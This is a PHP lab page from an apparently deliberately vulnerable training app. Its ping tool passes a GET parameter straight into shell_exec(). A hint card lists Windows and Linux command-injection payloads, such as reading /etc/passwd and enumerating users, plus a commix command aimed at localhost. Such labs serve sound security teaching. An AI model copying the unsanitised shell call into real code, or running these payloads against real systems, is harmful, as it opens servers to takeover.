<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'Command Injection GET';
include '../includes/header.php';
$output='';
if(isset($_GET['ip'])){
    $ip=$_GET['ip'];
    // INTENTIONALLY VULNERABLE
    $cmd = "ping -n 2 $ip";
    if(PHP_OS_FAMILY==='Linux') $cmd="ping -c 2 $ip";
    $output=shell_exec($cmd.' 2>&1');
    siem_log($conn,'CRITICAL','CMDI_GET',"CMDi GET: $ip",$cmd);
}
?>
<div class="container">
<div class="page-title">💻 Command Injection — GET</div>
<div class="page-desc">ID: cmdi-01 | CRITICAL — IP address passed directly to shell_exec()</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">🔌 Ping Tool</div>
  <form method="GET">
    <div class="form-group"><label>IP Address to Ping</label><input type="text" name="ip" value="<?php echo htmlspecialchars($_GET['ip']??'8.8.8.8'); ?>"></div>
    <button type="submit" class="btn btn-danger">📡 Ping</button>
  </form>
  <?php if($output): ?><div class="terminal" style="margin-top:10px;"><?php echo htmlspecialchars($output); ?></div><?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 Command Injection Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Windows Payloads</div>
  <code>8.8.8.8 & whoami</code><br>
  <code>8.8.8.8 & dir C:\</code><br>
  <code>8.8.8.8 & type C:\windows\win.ini</code><br>
  <code>8.8.8.8 & net user</code><br>
  <code>127.0.0.1 | systeminfo</code>
  </div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">⚡ Linux Payloads</div>
  <code>8.8.8.8; id</code><br>
  <code>8.8.8.8; cat /etc/passwd</code><br>
  <code>8.8.8.8 && whoami</code><br>
  <code>127.0.0.1 | ls -la /</code><br>
  <code>$(whoami)</code> — Subshell injection
  </div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">🔧 Burp + commix</div>
  <code>commix --url="http://localhost/vulnapp/labs/cmdi_get.php?ip=INJECT*"</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
